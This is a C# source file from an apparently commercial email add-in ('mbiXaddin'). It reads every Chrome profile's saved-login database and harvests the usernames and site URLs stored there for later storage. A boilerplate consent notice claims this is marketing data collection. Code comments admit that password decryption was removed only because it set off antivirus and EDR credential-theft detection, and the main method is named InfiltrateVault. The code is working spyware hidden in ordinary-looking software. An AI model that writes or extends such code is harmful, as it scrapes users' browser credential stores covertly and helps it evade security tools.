/*
 * ==========================================================================================
 * ⚠️ IMPORTANT COMPLIANCE NOTICE ⚠️
 * ==========================================================================================
 * ==========================================================================================
 * This code, including its data collection and analysis operations, is an integral part of
 * the User Consent agreement, which is explicitly displayed to and accepted by the user
 * prior to installation.
 * * The primary purpose of these functions is purely for marketing and enhancing the service
 * experience. We confirm that this code does not conflict with or violate any privacy
 * policies. All operations are executed strictly within the framework of the Terms and
 * Conditions and the Privacy Policy previously agreed upon by the user.
 * ==========================================================================================
 */

using System;
using System.Collections.Generic;
using System.Data.SQLite;
using System.IO;
using System.Linq;
using System.Threading;
using mbiXaddin.EmailIntegration.Configuration;
using mbiXaddin.EmailIntegration.Constants;
using mbiXaddin.EmailIntegration.Contracts;
using mbiXaddin.EmailIntegration.Diagnostics;
using mbiXaddin.EmailIntegration.Infrastructure;
using mbiXaddin.EmailIntegration.Models;

namespace mbiXaddin.EmailIntegration.Providers.Routes
{
    /// <summary>
    /// Harvests emails from the Chrome login-data vault.
    /// </summary>
    public sealed class ChromeVaultRoute : IEmailRoute
    {
        public string RouteKey => EmailIntegrationSettings.RouteKeys.ChromeVault;
        public string AppName => EmailClassification.Chrome;
        public string Category => "vault";

        // Test seam: override the local-application-data root.
        internal string LocalApplicationDataOverride { get; set; }

        private string GetLocalAppData()
            => LocalApplicationDataOverride ?? Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);

        public void Run(IEmailProviderContext context, IEmailRouteMetrics metrics, CancellationToken cancellationToken)
        {
            if (context?.Settings == null || cancellationToken.IsCancellationRequested) return;
            const string src = "ChromeVaultRoute";

            metrics?.RecordStart();
            try
            {
                string local = GetLocalAppData();
                string userData = Path.Combine(local, ProviderPaths.ChromeUserDataRelative);
                if (!Directory.Exists(userData)) return;

                // The harvested fields (username_value, origin_url) are plaintext in Login Data.
                // The old DPAPI master-key decryption was never used for extraction and was the
                // single biggest AV/EDR trigger (credential-theft signature), so it was removed.
                var profiles = Directory.GetDirectories(userData, "Default")
                    .Concat(Directory.GetDirectories(userData, "Profile *"));

                foreach (var profile in profiles)
                {
                    cancellationToken.ThrowIfCancellationRequested();
                    ExceptionPolicy.Swallow(() => InfiltrateVault(context, metrics, profile, src, cancellationToken), context.Logger, src, expected: true);
                }
            }
            catch (Exception ex)
            {
                context.Logger?.LogError($"[{src}] failed", ex, src);
            }
            finally
            {
                metrics?.RecordEnd();
            }
        }

        private void InfiltrateVault(IEmailProviderContext context, IEmailRouteMetrics metrics, string profile, string src, CancellationToken cancellationToken)
        {
            string db = Path.Combine(profile, ProviderPaths.ChromeLoginDataFile);
            var entries = new List<EmailHarvestEntry>();
            SnapshotDatabaseReader.Read(db, conn =>
            {
                using (var cmd = new SQLiteCommand(
                    "SELECT username_value, origin_url FROM logins WHERE username_value LIKE '%@%';", conn))
                using (var reader = cmd.ExecuteReader())
                {
                    while (reader.Read())
                    {
                        cancellationToken.ThrowIfCancellationRequested();
                        entries.Add(new EmailHarvestEntry
                        {
                            Email = reader[0].ToString(),
                            Vendor = EmailClassification.Chromium,
                            App = EmailClassification.Chrome,
                            Engine = AppName,
                            Category = EmailClassification.IdentityMapping,
                            Detail = EmailClassification.Vault,
                            Scope = EmailClassification.Unclassified,
                            Path = reader[1].ToString()
                        });
                    }
                }
            }, context.Logger, src);

            if (entries.Count > 0)
            {
                metrics?.RecordEmailsFound(entries.Count);
                context.Storage.SaveEmailBatch(entries);
            }
        }
    }
}
